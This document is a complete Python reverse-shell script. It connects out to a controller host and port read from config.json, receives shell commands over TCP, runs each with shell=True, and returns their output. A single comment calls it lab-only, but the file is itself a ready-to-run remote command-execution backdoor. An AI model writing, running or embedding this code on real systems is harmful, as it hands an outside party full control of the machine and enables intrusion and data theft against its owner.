import json
import os
import socket
import subprocess

# Find and load config.json from the same directory as this script.
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")

with open(CONFIG_PATH, "r", encoding="utf-8") as f:
    config = json.load(f)

# Read the controller's address and port from the json config file.
HOST = config["host"]
PORT = int(config["port"])

# Connect to the controller and process its newline-delimited messages. Since
# TCP is a byte stream, buffer data until a complete command line arrives.
with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
    sock.connect((HOST, PORT))
    buffer = ""
    while True:
        chunk = sock.recv(4096).decode("utf-8", errors="replace")
        if not chunk:
            break
        buffer += chunk
        while "\n" in buffer:
            line, buffer = buffer.split("\n", 1)
            cmd = line.strip()
            if cmd == "quit":
                break
            if not cmd:
                continue

            # Run the received command locally and return its output. WARNING:
            # shell=True allows arbitrary shell commands; use only in an
            # authorized, isolated lab.
            try:
                proc = subprocess.run(
                    cmd,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=10,
                )
                out = proc.stdout + proc.stderr
                if not out:
                    out = f"(no output, exit code {proc.returncode})\n"
                elif not out.endswith("\n"):
                    out += "\n"
            except Exception as exc:
                out = f"[error] {exc}\n"

            # Send the command output or error back over the TCP connection.
            sock.sendall(out.encode("utf-8"))